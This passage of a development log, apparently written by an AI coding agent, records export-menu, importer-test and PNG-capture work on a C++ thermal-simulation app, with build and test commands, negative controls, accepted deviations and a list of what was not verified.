- (b) The model treats "loopResult is set" as a loop station (`if (app.plate.loopResult && (sharesOwner(...) || true))`; the plain `if (app.plate.loopResult)` form does not compile under `-Werror` because `sharesOwner` becomes unused): `FAIL: owner: a separate plate.result is stamped without a station`, `FAIL: owner: a separate plate.result uses the plain engine stamp: plate-loop=loop-engine-test;plate-engine-test`, `FAIL: owner: a stale failed loop beside a plain ok result: Plate summary (CSV) is enabled with no tooltip` (and three more), `export_tables_test: 6 failure(s)`.
- (c) The title ignores `inputsCurrent` (`if (false) tail += ...`): `FAIL: uniform: inputsCurrent false changed more than line 2`, `FAIL: adaptive: inputsCurrent false changed more than line 2`, `FAIL: title: a stale result ends with ' units=m,C inputs_current=false'`, `FAIL: title: 300-byte release line, hash fnv1a64:0123456789abcdef, stale: the hash and tokens are not whole at the end`, the same for hash `unavailable`, `5 check(s) failed`.

Deviations recorded, accepted:

- A UTC helper (`utcNowText`) beside the brief's two named helpers: the new handlers and the moved transient handler format `exported_utc` the same way, so the transient handler's inline block became a call. Its output is unchanged. The transient dialog's default name now comes from `exportDefaultFileName(TransientMarch, localDateText())`, which gives the same `transient-march-<date>.csv`.
- The model carries one extra tooltip beyond the brief's list (an ok march with an empty time axis) and one for a loop station that is not in the loop result.
- The VTK item's error message for an absent field is `VTK export: the result has no temperature field`; it is reached only when the model says enabled, so a result that passes `ok` but holds no grid.
- Still carried to 2E, as the brief directs: the 1C.2 item "one `transientRunStale` helper for `exportCsv` and `takeTransientLiveData`". `takeTransientLiveData` is not a handler this menu calls, so the stale expression is still written twice.
- No [F]-owned header changed (`export_field_vtk.hpp` carries no [F] banner; the `chrome_state.hpp` and `top_bar.cpp` files are untouched), so no E17-F1 row was added.

Not verified here:

- Acceptance test 12, the engineer walkthrough, was not executed: it is a manual window script for `cryostudio.exe` from a `dev-w64devkit-full` build and waits for the Windows session (ruling 27) or a person here. Steps: 1) Start `cryostudio.exe --plate-demo validation/designs/plate-e1-sample-r134a.design.json`; it stages the sample plate and runs it (File > Open of that file loads no mesh, because the design names the sample, so the plate cannot run from Open). 2) File > Export > Plate summary (CSV); open it in Excel; T_max matches the screen to 0.1 C. 3) File > Export > Coolant channel march (CSV); chart T_fluid_C against s_mm. 4) File > Export > Temperature field for ParaView (VTK); in ParaView apply Threshold solid >= 1 and colour by T_C; the maximum matches the screen within 0.01 C. 5) Plate viewport image: skip until 1C.6 adds it; then the PNG shows the legend and a footer whose hash equals the CSV input_hash. 6) Change hCoolant without running; export Plate summary again: inputs_current: false with the same input_hash; export the field again: its title ends with inputs_current=false. 7) Run the cycle; File > Export > Cycle state points (CSV); a state point row matches the screen table. Also: hover each greyed item before any run and read its reason, and cancel one dialog to see nothing written.
- The Excel list-separator check on a team PC (D-E17-5, the owner's).
- Any click of File > Export, here or on Windows: no test drives the menu, so the submenu's drawing, the hover tooltips, the dialogs and the writes from the menu are compile-checked and argued from shared code only. On Linux the save dialog needs `zenity`, which was not exercised.
- The `_WIN32` branches at runtime (IFileDialog, the UTF-8 path open, `gmtime_s` and `localtime_s`), and the Windows battery and MSVC.
- ParaView reading a file whose title carries `inputs_current=false`.

### 1D.4 — Importer and Waterblock pins (Linux aarch64, 2026-11-24)

Branch `agent/e17/1d.4-importer-waterblock-pins`, from integration tip `49784c8`. Code commit `2d5dc36` (the three test files and the brief); this entry is the docs-only evidence commit after it. No production source, CMake file, fixture, golden or output changed.

What changed.

- `native/apps/cryostudio/tests/plate_import_test.cpp`: test 5 as a new function `solidHeaderAndBodies()` called last in `run()`, after the migration cases (existing cases untouched). It writes a binary STL (80-byte header starting `solid`, little-endian fields byte by byte through `std::bit_cast`, binary mode) under `std::filesystem::current_path()`, removed after each case. Case 1: boxes 60 x 20 x 8 mm and 24..36 x 5..15 x 9..10 mm (1 mm gap), 24 triangles, 1284 bytes; import returns true, two bodies named "Body 1" and "Body 2", load face NegY, merged extents 0.060 x 0.010 x 0.020 m within relative 1e-6. Case 2: the small box from (60, 20, 8) to (72, 30, 9) mm shares one corner; one body, named "Body 1".
- `plate_panel_model_test.cpp`: one new check, "1D test 6", directly after the existing mesh-unit check: `meshUnitFactor(Inch) == 0.0254`, `meshUnitFactor(Mm) == 0.001`, `meshUnitLabel(Mm) == "mm (typical CAD export)"`, `loadFaceLabel(NegY) == "-y"`.
- `e16_defaults_test.cpp`: test 7 inside the `result.channels&&result.adaptive` block, after its print, guarded by `id=="waterblock"&&argc<=2`: mixedExitTemperature present, duty within 0.4 W of 200 W, totalPower exactly 200, rise inside the band; each failure prints a line to stderr and clears `valid`. The Waterblock output line now also prints ` duty=... mixedExitT=... exitRiseK=... totalPower=...` at 15 significant digits through a separate ostringstream.

Measurement (first band 2.39 plus or minus 0.06 K, the spec's 2.33 to 2.45 K, then tightened). Tree `49784c8` plus the test edit, 2026-11-24, `cryostudio::e16_defaults -V`:

`waterblock minCellSize=0.0005 ok=1 ... channelConverged=1 outerIterations=24 transferRel=3.43334e-13 energyRel=4.80327e-12 duty=199.99999999869 mixedExitT=302.392336788897 exitRiseK=2.3923367888969 totalPower=200 cells=23670 levels=3 resolution=2 ... qualified=1`

- Duty 199.99999999869 W, mixed exit T 302.392336788897 K = 29.242336788897 °C (29.2 to one decimal), rise 2.3923367888969 K, totalPower 200 W. The hand check `\Delta T = \frac{200}{0.020 \times 4180.6} = 2.3920` K agrees to 0.0003 K. Inside the spec's first band, so no stop rule.
- The first Waterblock run was discarded unread (the output tail cut off the line); the run recorded above is the second. Two further runs (after tightening, and on the committed tree) printed the same duty, mixed exit T, rise, outerIterations, transferRel and energyRel to every printed digit.
- Band as committed: `kWaterblockExitRiseK = 2.3923` and `kWaterblockExitBandK = 0.02`, in a comment giving the full-precision value, platform, engine `e7-sp-native-1.0.0` (named in the comment only), tree and date.

Commands and results.

- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::(plate_import|plate_panel_model)' --output-on-failure`: `100% tests passed, 0 tests failed out of 2`.
- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::e16_defaults' -V` after tightening: `Test #245: cryostudio::e16_defaults ......... Passed 62.63 sec`.
- On commit `2d5dc36`: `gates.sh .../lane7 native`: `native build OK`, `100% tests passed, 0 tests failed out of 260`, `native ctest gate PASSED` (log `native-ctest-20261124-073047.log`); no retry needed, `region_editor_model` passed. `wincross.sh .../lane7`: `wincross compile check PASSED` (log `wincross-20261124-073255.log`); it compiled `tests/plate_import_test.cpp.obj`, `tests/plate_panel_model_test.cpp.obj` and `tests/e16_defaults_test.cpp.obj` and linked all three `.exe`. Nothing executed. A final `-V` run of `e16_defaults` on the committed tree printed the same line as above (Passed 56.40 sec); the gate log itself does not carry the line because ctest runs without `-V` there. `gates:web` not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Negative controls, each a temporary edit restored from a copy and never committed.

- Band centre moved to 2.4423 (0.05 K): `waterblock: exit rise 2.39234 K is outside 2.4423 +/- 0.02 K`, the waterblock line ends `qualified=0`, `cryostudio::e16_defaults ***Failed`.
- Expected label `"-y"` changed to `"+y"`: `FAIL: 1D test 6: inch factor 0.0254, mm factor 0.001 labelled "mm (typical CAD export)", load face NegY labelled "-y"`.
- Case 2's small box moved to start at (61, 20, 8) mm so no corner is shared: `FAIL: 1D test 5 case 2: parts that touch at one exact corner merge into one body - bodies=2` and `FAIL: 1D test 5 case 2: the merged body is named "Body 1"`.

Per-environment pin first minted here (E18 [F] ruling 8). The band centre 2.3923 K is a Linux aarch64 value (GCC 13.3, `dev-linux-gcc`). For the owner's Windows machine to confirm: from `native/`, after `cmake --preset dev-w64devkit-full` and `ninja -C build\dev-w64devkit-full`, run `ctest --test-dir build\dev-w64devkit-full -R "cryostudio::e16_defaults" -V` and read `exitRiseK` on the waterblock line, along with `duty`, `mixedExitT` and `totalPower`. If it is within 0.02 K of 2.3923 the test passes there and nothing changes. If it differs by more than 0.02 K the test fails on Windows, and what happens to the band (a per-platform centre, one band wide enough for both, or other) is the owner's decision; the band was not widened in advance and has no platform branch. CoolProp water properties and `std::pow`/`std::cbrt` in the single-phase closures are not correctly rounded by every C library (E18 ruling 30), which is why a difference is possible, though the energy balance should keep it small.

Carried to 1D.3. No draft sentence disagrees with a pinned value:

- `getting-started.md` "**Mixed exit T** should therefore read about 29.2 °C": measured 29.2423 °C, agrees. "**Total power** should read 200 W": 200 exactly. "**Plate duty** should match **Total power** within a few tenths of a watt": 199.99999999869 W, agrees (the test allows 0.4 W).
- `solidworks-export.md` "A new import uses **-y**", "**mm (typical CAD export)**", the inch factor, "named "Body 1", "Body 2" and so on": all pinned and agree. "Parts that touch at an exact shared corner or edge merge into one body": only the corner is tested and it agrees; the edge case is not pinned.
- Two arithmetic items, not measured, that change no pin: (a) spec 1D's Formulas check value reads "Mixed exit T 302.04 K = 29.19 °C", but `300 + 2.392` is 302.392 K, which is 29.24 °C; the spec's band and the draft's "about 29.2 °C" are consistent with 302.392 K, so the spec sentence is a slip. (b) The draft's "about 28.1 °C" at 40 g/s: `26.85 + 1.196 = 28.046` °C, which a one-decimal display shows as 28.0, inside test 9's 28.0 to 28.2 °C band; 1D.3 may say "about 28.0 °C". This step did not run 40 g/s. Spec 1D was not edited. The drafts were not edited.

Deviations from the spec and the brief: none in behaviour. The spec's "inside id=='waterblock'" has no waterblock branch at HEAD, so the checks sit in the channel block under an `id=="waterblock"&&argc<=2` guard, as the brief directs.

Not verified here: the Windows run of the three tests (and MSVC `/W4 /WX`; wincross compiled only); the Windows value of the exit rise (above); the GUI display of Mixed exit T (1D.6); that real SolidWorks binary STL headers start with `solid` and that touching parts share exact vertices (the spec's own "Not verified", the tests pin only the importer's behaviour on files written to that shape).

### Wave 12 and 13 merge on Linux aarch64 (2026-11-24)

1C.5 (PR #128) and 1D.4 (PR #132) merged into `agent/e17-e18-integration`, with 2E.7, 2F.1 and 2E.2 of E18 ([F] ruling 39). On the combined tree:

- `gates.sh native`: `100% tests passed, 0 tests failed out of 263` (log `native-ctest-20261124-105902.log`).
- `wincross.sh`: `wincross compile check PASSED`.
- The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

1C.6 is built and committed on its branch and waits for review. 1D.2 has not started.

### 1C.6 — PNG capture (2026-11-24, branch `agent/e17/1c.6-png-capture`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane1`, preset `dev-linux-gcc`, on `agent/e17/1c.5-export-menu` at `7b7c9fb` (1C.5 was in review then and has since merged as PR #128). Code commit `88070c2`; this entry is the docs-only evidence commit on top of it. Step 1C.6 is [O]; no brief was written for it (ruling 15 covers Sonnet-tier steps).

What the step built:

- **Vendored stb.** `native/third_party/stb/stb_image_write.h` (v1.16; first line `/* stb_image_write - v1.16 - public domain - http://nothings.org/stb`) and `LICENSE`, fetched raw from `nothings/stb` at commit `a570af1f275acc0efac14ead09bcd6fbc961c98c` (2022-03-13, the last change to the file before 2026: v1.16 as it stood on master from March 2022 to June 2026; the v1.16 release commit `1ee679ca` plus a `= {0}` warning fix). URLs `https://raw.githubusercontent.com/nothings/stb/a570af1f275acc0efac14ead09bcd6fbc961c98c/stb_image_write.h` and `.../LICENSE`. SHA-256: header `39338e4875cfcd13c391bc96e78757b912d9ed27c0cf9d19db06eb8ce09ec23d`, LICENSE `bebfe904b14301657e4e5d655c811d51fd31b97c455b9cc2d8600d6bac6cff63`. Recorded in `native/third_party/stb/UPSTREAM.md` and in a `MANIFEST.json` entry (`name` stb_image_write, `version` 1.16, `commit`, `spdx` `MIT OR Unlicense`, `licenseFile` `stb/LICENSE`, `scope` shipped, `sourceUrl` `https://github.com/nothings/stb`). Upstream has since changed the file under the same label (June to November 2026) and released v1.17 to v1.19 (November 2026); not taken, because the spec names v1.16, and noted in UPSTREAM.md. `docs/legal/license-posture.md` and `NOTICE` list no components by name (they point at the manifest and the generator), so neither changed. The Credits screen reads the manifest at configure time, so it lists the new entry with no code change.
- **Warnings.** `png_write.cpp` is the one unit that defines `STB_IMAGE_WRITE_IMPLEMENTATION`, with `STB_IMAGE_WRITE_STATIC` (stb's symbols private to the unit) and `STBI_WRITE_NO_STDIO` (memory only). The stb directory is a SYSTEM include of `cryostudio` and `cryostudio_png_write_test` (the `cryo_props` idiom for CoolProp's headers), so the vendored header's warnings stay out of `-Wall -Wextra -Werror` while `png_write.cpp`'s own code stays under it. The build gives no warning.
- **`png_write.{hpp,cpp}`**: `struct CropRect {x, y, width, height}`, `kPngMaxSide = 16384`, `std::uint32_t captureBytesPerPixel(VkFormat)`, `bool captureFormatSupported(VkFormat)`, `std::optional<CropRect> cropRectFromUi(minX, minY, maxX, maxY, scaleX, scaleY, fbWidth, fbHeight)` (each edge times `DisplayFramebufferScale`, minimum floored and maximum ceiled, clamped), `std::optional<std::vector<std::uint8_t>> cropToRgb(VkFormat, const std::uint8_t* pixels, std::size_t byteCount, std::uint32_t width, std::uint32_t height, std::size_t rowBytes, const CropRect&)` and `std::optional<std::string> encodePng(const std::vector<std::uint8_t>& rgb, std::uint32_t width, std::uint32_t height)`. Formats: B8G8R8A8, R8G8B8A8, B8G8R8 and R8G8B8, each `_UNORM` and `_SRGB`; anything else is refused and disables the items. sRGB against UNORM: the copy is raw texels, and in both cases the stored bytes are the sRGB-encoded values the screen shows (an `_SRGB` image encodes on write; a `_UNORM` image under `VK_COLORSPACE_SRGB_NONLINEAR_KHR` is presented as sRGB), so the crop only reorders channels and drops alpha, and applies no transfer function. The test checks a mid-grey `0x80` texel stays `0x80` in every format.
- **`vk_buffers.{hpp,cpp}`**: `findMemoryType`, `struct HostBuffer` (now with an out-of-line `destroy`) and `createHostBuffer`, moved unchanged from `workshop_renderer.cpp`, which now includes the header (its `createDeviceBuffer` keeps using both).
- **`GpuWindow`**: `createOrResizeSwapchain` queries `vkGetPhysicalDeviceSurfaceCapabilitiesKHR` on every (re)build and passes `VK_IMAGE_USAGE_TRANSFER_SRC_BIT` as `image_usage` when `supportedUsageFlags` has it; new `bool canCapture() const` (usage, a swapchain, a format `cropToRgb` reads) and `bool swapchainTransferSrc() const` (the usage half, for the tooltip). The surface format accessor already existed as `swapchainFormat()`, and is used as it is.
- **`renderAndPresentFrame(GpuWindow&, ImDrawData*, FrameCapture* capture = nullptr)`**: with a capture, after `vkCmdEndRenderPass` the same command buffer records an image barrier `PRESENT_SRC_KHR` to `TRANSFER_SRC_OPTIMAL` (source stage all commands, which covers the render pass's own final transition), one `vkCmdCopyImageToBuffer` of the whole image into a host-visible, coherent buffer from `createHostBuffer`, then one barrier back to `PRESENT_SRC_KHR` together with a buffer barrier to host reads. After `vkQueuePresentKHR` it waits on that frame's fence (the one wait the capture adds) and copies the texels out; a guard frees the buffer on every path, waiting on the fence first once submitted. `struct FrameCapture {captured, error, format, width, height, rowBytes, pixels}`. Without a capture the recorded commands are exactly as before. An `OUT_OF_DATE` at acquire leaves no error, so the shell asks again on the next frame.
- **View-model** (`ui/export_menu_model`): `ExportMenuItem` gains `WindowImage` and `PlateViewportImage` after `TransientMarch`. New: `struct ExportImageFacts {swapchainTransferSrc, captureSupported, framebufferVisible, plateViewportShown, plateViewportResult}`, `std::vector<ExportMenuEntry> exportImageEntries(const AppState&, const ExportImageFacts&)`, `enum class ExportImageResult {None, Cycle, Plate}`, `struct ExportImageSource {kind, cycle, plate}`, `ExportImageSource exportImageSource(const AppState&, ExportMenuItem, const ExportImageFacts&)`, `ExportStamp exportImageStampFor(const AppState&, const ExportImageSource&, const std::optional<std::string>& inputHash, const std::string& exportedUtc)` and `std::string exportImageFooter(const std::string& releaseLine, const ExportStamp&, ExportImageResult)`. `exportDefaultFileName` gives `window-image-<date>.png` and `plate-viewport-image-<date>.png`; `exportStampFor` treats the PNG items like the transient item (identity only).
  - Labels: `Window image (PNG)` (separator before it, after the transient item) and `Plate viewport image (PNG)`.
  - Enable rules: both need `swapchainTransferSrc`, `captureSupported` and a visible framebuffer. The window image needs no result. The viewport image needs the viewport drawn in the last frame and an ok result in it (a retained `lastCompletedResult` counts).
  - Tooltips: `This display driver does not let the app copy the window image (no TRANSFER_SRC on the swapchain), so PNG export is unavailable. CSV and VTK export still work.`; `The window's pixel format cannot be exported as PNG. CSV and VTK export still work.`; `The window is minimized or has no pixels. Restore the window first.`; `Open Plate Lab so the plate viewport is on screen.`; `The plate viewport shows no result yet. Run the plate simulation first.`; and 1C.5's failed-plate tooltip for a failed result.
  - Which result stamps the image (draft "Which result stamps the image"): the viewport image stamps the viewport's result, `retainedPlateViewportResult(plate.result, plate.lastCompletedResult)`, the same value the shell passes to `drawPlateViewport`. The window image stamps the ok cycle result in Builder and Results, the viewport rule in Plate Lab, and none in Workshop or without an ok result.
  - Stamps: a cycle image is `exportStampFor(app, CycleSummary, ...)`; an image of `plate.result` is `exportStampFor(app, PlateSummary, ...)`, so a loop station is handled as in 1C.5; a retained `lastCompletedResult` gets `engineStamp` and `meshDescriptor` of that result and `inputsCurrent` false (spec "Edge cases"). The hash is `publishedFingerprint` of the shown result (owner equivalence resolves the retained result, as test 3 checks), else `unavailable`.
  - Footer: `<releaseLine()> | result: <cycle|plate> | <input_hash> | <mesh> | <exported_utc>`, then ` | inputs_current: false` for a stale result; `<releaseLine()> | result: none | <exported_utc>` without a result. The time is the stamp's `exportedUtc` and nothing else reads a clock; the PNG carries no tIME chunk.
- **Shell** (`window_app.cpp`): `ShellState::PngCapture` (the request, one settle frame, the capture-frame flag, the window facts, the menu bar's bottom edge, the viewport rectangle and result, the capture area and stamp). The Export submenu draws `exportImageEntries` after the seven 1C.5 items; a click runs `requestPngCapture`, which arms the request only when the item is enabled. Next frame: the menu closes (the settle frame). The frame after is the capture frame: at the end of `buildUi`, `preparePngCaptureFrame` re-checks the rules on this frame's facts (dropping the request with the reason if the item is no longer available), sets the area (Window image: the main viewport below the main menu bar; Plate viewport image: the `platelab-center` child's clip rectangle as drawn this frame), builds the stamp and draws the footer on the foreground draw list. The main loop passes a `FrameCapture` to `renderAndPresentFrame` on that frame only, then `finishPngCapture` crops (ImGui rectangle less `DisplayPos`, times `FramebufferScale`), encodes and calls the shared `saveExportFile` (filter `PNG image (*.png)`, extension `png`) and `writeExportBytes`. The main loop sets the window facts from `GpuWindow` before each `buildUi`.
- **Tests.** New `tests/png_write_test.cpp`, ctest `cryostudio::png_write` (labels `cpu;app`): for each of the eight formats, a 4x4 buffer (alpha `0x7f`) cropped to 2x2 at (1,1); every texel in R, G, B order, red `(255,0,0)`, grey `0x80` unchanged; the PNG starts `89 50 4E 47 0D 0A 1A 0A`, IHDR is 2x2, bit depth 8, colour type 2; the test then decodes the PNG itself (chunk CRCs, IHDR first and IEND last, a small inflate of the stored and fixed-Huffman blocks stb writes, the five row filters, the Adler-32) and compares it texel for texel; the same pixels give the same bytes in every format and twice over. A 97x61 gradient with a padded stride, cropped to 80x50 away from the origin, decodes back to the crop. Refusals (an unsupported format, a rectangle past the edge, an empty rectangle, a short buffer, a short stride, wrong RGB size, an empty image, a side above `kPngMaxSide`) and `cropRectFromUi` at scales 1, 1.5 and 1.25, clamped and empty. Pin: the 79-byte 2x2 PNG hashes to FNV-1a 64 `740e1380aeba8d53`. It depends on nothing machine-specific: stb's deflate (fixed Huffman, or stored when smaller) and its filter choice are integer arithmetic on the pixels alone, with no floating point, clock or locale; it changes only if the vendored header changes. `tests/export_tables_test.cpp` gains `imageModelChecks()`, run after `viewModelChecks()`: labels, order and separator; the seven 1C.5 entries unchanged; every enable rule and tooltip above; the window image's source in Builder, Results, Plate Lab and Workshop and for a failed cycle; the cycle and plate image stamps equal to the CSV stamps field by field; the retained-result stamp; the plate, stale, cycle and none footers; the two default names. No existing assertion changed.
- **Docs.** `native/apps/cryostudio/README.md`: one paragraph on the two PNG items after the 1C.5 File > Export paragraph. Draft `docs/specs/drafts/docs/export-formats.md`, "Images: PNG". Old: "The capture frame draws a one-line footer at the bottom of the captured area:". New: "The capture frame draws a footer (one line where it fits) at the bottom of the captured area:". Added after the footer line: the ` | inputs_current: false` token, the `result: none` form, that every value comes from the stamp, the shrink and wrap rule, the default names, and no time chunk. Added to "Which result stamps the image": the retained-result rule, and that a result with `ok` false counts as none.

Commands and the output relied on:

- `cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache`, then `ninja -C native/build/dev-linux-gcc -j 8`: builds with no warning.
- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::(png_write|export_tables|export_field_vtk|window_frame_renderer)$|gpu::window_lifecycle$|workshop' --output-on-failure`: `100% tests passed, 0 tests failed out of 16`. `png_write` prints `2x2 PNG: 79 bytes, fnv1a64 740e1380aeba8d53`.
- `node scripts/check-licenses.mjs`: exit 0, `check-licenses: OK — native/third_party MANIFEST valid.`, `check-licenses: GATE PASSED.`
- `node scripts/generate-third-party-notices.mjs --out <scratch>/NOTICES.txt`: exit 0, `generate-third-party-notices: OK — 16 components`, with `stb_image_write (1.16)`, `SPDX: MIT OR Unlicense`, `Upstream pin: a570af1f275acc0efac14ead09bcd6fbc961c98c` and the licence text. Written outside the repository; nothing in the repository was regenerated.
- `npx vitest run src/engine/validation/checkLicenses.test.ts src/engine/validation/thirdPartyNotices.test.ts`: `Test Files  2 passed (2)`, `Tests  23 passed (23)`. They test the two scripts on fixture trees and do not read the real manifest; run because the manifest is the scripts' input. No script changed, so `gates.sh web` was not needed.
- `ctest ... -R credits`: `cryostudio::credits` passes with the new manifest entry embedded.
- Window smoke, from the scratch directory `/tmp/claude-1000/-home-jiachengliu/e9e91850-8b21-486d-ad81-fdb6115caf12/scratchpad/smoke2` (DISPLAY `:1`, llvmpipe): `cryostudio --demo-run r290-chiller-1kw --frames 60` printed `swapchain format: 44` (`B8G8R8A8_UNORM`), `rendered 60 frames`, `shutdown clean`, exit 0; no `imgui.ini` in the worktree.
- Capture smoke, a temporary edit restored from a saved copy and never committed: an environment hook armed `requestPngCapture` at a fixed frame and wrote the encoded bytes to the scratch directory instead of opening the dialog. `--demo-run r290-chiller-1kw --frames 80` (Results view): `wrote 119969 bytes rect 0,21 1280x779 of 1280x800 fmt 44`, footer `Cryo Studio dev (7b7c9fb47005) | result: cycle | fnv1a64:a612d24e0a612af5 | none | 2026-11-24T15:46:04Z`; the image shows the Results view below the menu bar with the right colours, and Python's `zlib` decodes it (`IHDR 1280 779 8 2`, inflated length equals `(3w+1)h`, every chunk CRC valid). `--plate-demo validation/designs/plate-e0-sample-200w.design.json --frames 200` (Plate Lab): the window image (`rect 0,21 1280x779`) and the viewport image (`rect 320,98 526x670`) both carry `fnv1a64:dd6c7aaf95a8d61b` and the uniform mesh line; the viewport image shows the field, the legend and the controls. In that 526 px viewport the footer at 60 % size was still cut off before the time, so the footer now wraps at its ` | ` separators when one line cannot fit; the re-run shows it on two lines. `git diff` against the saved copy showed only the hook lines before the restore.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native` on `88070c2`: `native build OK`, `100% tests passed, 0 tests failed out of 261`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261124-074824.log`; `cryostudio::png_write`, `cryostudio::export_tables`, `cryostudio::credits` and `gpu::window_lifecycle` pass in it). 261 is 1C.5's 260 plus `png_write`.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1` on `88070c2`: `wincross compile check PASSED`. Objects compiled for this step, all newer than the commit: `cryostudio.dir/{png_write,vk_buffers,gpu_window,window_frame_renderer,window_app,workshop_renderer}.cpp.obj`, `cryostudio.dir/ui/export_menu_model.cpp.obj` and `cryostudio_png_write_test.dir/png_write.cpp.obj` (stb's `_WIN32` defines included). Nothing executed.
- `gpu::window_lifecycle` covers window creation with the new swapchain usage, frames rendered and presented with no capture requested, the File menu built every frame, `--simulate-close-at` and a clean shutdown, here on llvmpipe; it opens no menu and requests no capture.

Negative controls (each a temporary edit restored from a saved copy, never committed):

- (a) `B8G8R8A8` read as `R8G8B8A8` in `cropToRgb`: `FAIL: B8G8R8A8_UNORM: every cropped texel in R, G, B order, alpha dropped`, `FAIL: B8G8R8A8_UNORM: the red source texel is RGB (255,0,0)`, `FAIL: B8G8R8A8_UNORM: decoded red texel is (255,0,0)`, the same for `_SRGB`, and `the same pixels give the same bytes in every format` fails for the formats after it.
- (b) `stbi_write_force_png_filter = 4` (Paeth on every row): the decode still matches, and `FAIL: the 2x2 encoding matches its pin (6cde9eb3a473600f)`. (Lowering the compression level to 5 left the 2x2 bytes unchanged, since 12 bytes hold no back reference, so it is not a control.)
- (c) The footer never adds the stale token: `FAIL: image: a stale footer ends with inputs_current: false: ...`, `export_tables_test: 1 failure(s)`.

Deviations recorded, accepted:

- The viewport rectangle is recorded in `window_app.cpp` at the `platelab-center` `BeginChild`, where the child window lives, and not in `ui/platelab/plate_viewport.cpp` as the change table says: `drawPlateViewport` draws into that child and opens no child of its own, and the rectangle is one line where the child is created. `plate_viewport.cpp` is unchanged.
- The PNG rules sit in a new `exportImageEntries` beside `exportMenuEntries` and not inside it, as the 1C.5 header comment had planned: they read window facts `AppState` does not hold, and keeping `exportMenuEntries` at seven items leaves every 1C.5 assertion as it was. The header comment now says so. The shell draws both lists in one submenu.
- The footer adds ` | inputs_current: false` for a stale result, beyond the draft's footer line: D-E17-8 says a stale result is stamped not current, and the spec's edge case stamps a retained viewport result with `inputs_current` false; this is how the image says it (ruling 33 did the same for the VTK title). The draft is updated.
- The footer wraps at its separators when one line does not fit even at 60 % size, so a narrow viewport keeps every field; the draft said one line.
- The footer is drawn over the bottom strip of the captured area, as the draft says, and can cover the lower edge of the legend when the field image reaches the bottom of the viewport child (seen in the smoke: the legend's colour bar stays visible, part of its frame is covered). Reserving room would change the layout of the capture frame, which the step's rule forbids.
- One settle frame between the click and the capture frame, so the File menu and the Export submenu are never in the image. A tooltip that a widget under the pointer shows at once would be captured, since it is on screen.
- The PNG is encoded before the save dialog opens, as every export builds its bytes first; a cancelled dialog writes nothing. Encoding runs on the UI thread after the capture frame is presented; it does not lengthen the capture frame, whose only added wait is the one fence.
- `swapchainFormat()` already existed and serves as the spec's surface format accessor; `swapchainTransferSrc()` was added for the tooltip.
- No [F]-owned header changed (`gpu_window.hpp`, `window_frame_renderer.hpp`, `export_menu_model.hpp`, `png_write.hpp` and `vk_buffers.hpp` carry no [F] banner), so no E17-F1 row was added.

Carried to 2E.2b: `exportImageStampFor` (`ui/export_menu_model.cpp`) stamps a retained `lastCompletedResult` with `inputsCurrent` false; switch it to `fingerprintInputsCurrent(publishedFingerprint(retained), currentPlateFingerprint(app))` together with `exportStampFor`, and add the retained-result case to the `export_tables` `inputs_current` tests.

Not verified here:

- Acceptance test 12, the engineer walkthrough, was not executed: it is a manual window script for `cryostudio.exe` from a `dev-w64devkit-full` build and waits for the Windows session (ruling 27) or a person here. Steps as 1C.5 recorded them, with step 5 now live: 1) Start `cryostudio.exe --plate-demo validation/designs/plate-e1-sample-r134a.design.json`; it stages the sample plate and runs it. 2) File > Export > Plate summary (CSV); open it in Excel; T_max matches the screen to 0.1 C. 3) File > Export > Coolant channel march (CSV); chart T_fluid_C against s_mm. 4) File > Export > Temperature field for ParaView (VTK); in ParaView apply Threshold solid >= 1 and colour by T_C; the maximum matches the screen within 0.01 C. 5) In Plate Lab, File > Export > Plate viewport image (PNG); save it; open the PNG: it shows the field and the legend, the Export menu is not in it, and its footer reads `Cryo Studio <version> (<commit>) | result: plate | fnv1a64:<hash> | uniform ... | <time>` with the hash equal to the CSV's `input_hash` from step 2. Also File > Export > Window image (PNG): the image starts below the main menu bar and carries the same footer. 6) Change hCoolant without running; export Plate summary again: `inputs_current: false` with the same `input_hash`; export the field again: its title ends with `inputs_current=false`; export the viewport image again: its footer ends with `| inputs_current: false`. 7) Run the cycle; File > Export > Cycle state points (CSV); a state point row matches the screen table; switch to Results and export Window image (PNG): `result: cycle` with the cycle CSV's hash. Also: hover each greyed item before any run and read its reason; cancel one dialog and see nothing written; repeat step 5 at 125 % and 150 % Windows scaling and check the crop edges.
- `scripts/native/run-gpu-gates.ps1` and the Windows battery must run on the owner's Windows machine before merge (the step changes the window's swapchain usage and frame recording; it touches no shader and nothing under `libs/conduction/src/vk`). Whether the target GPUs report `TRANSFER_SRC` for the swapchain, and which format they choose, is untested there; here llvmpipe reports it and chooses `B8G8R8A8_UNORM`, so the other seven formats are checked only by the unit test.
- Any click of File > Export, here or on Windows: no test drives the menu. The capture path itself ran here only through the temporary hook above, which called the same `requestPngCapture` the menu calls and replaced only the dialog and the write.
- The `_WIN32` branches at runtime (the dialog's PNG filter and the UTF-8 path open), MSVC (`/external:I` handling of the SYSTEM include), and stb byte stability under MSVC (spec "Not verified"; the pin should hold, see above).
- The cost of the capture fence wait on a real GPU, and HiDPI crops where `DisplayFramebufferScale` is not 1 (on Windows GLFW reports 1; the scaling is unit-tested only).
- Review note: in step 5 of the walkthrough, check at 100 %, 125 % and 150 % scaling that the footer does not hide the legend's colour bar or its end labels.

### 1D.2 — Help menu, opener, About release line (Linux aarch64, 2026-11-24, branch `agent/e17/1d.2-help-menu`, IN REVIEW)

Built on `agent/e17-e18-integration` at `13b9df1` in worktree `/home/jiachengliu/cryo-wt/lane7`, preset `dev-linux-gcc`. No [F]-owned header changed.

Files: `ui/help_links.{hpp,cpp}` (new), `win32_dialog.{hpp,cpp}`, `window_app.cpp`, `CMakeLists.txt`, `tests/help_docs_test.cpp` (new). Ruling 39 (a) and (b) are a separate commit (`e16_defaults_test.cpp`, `plate_import_test.cpp`).

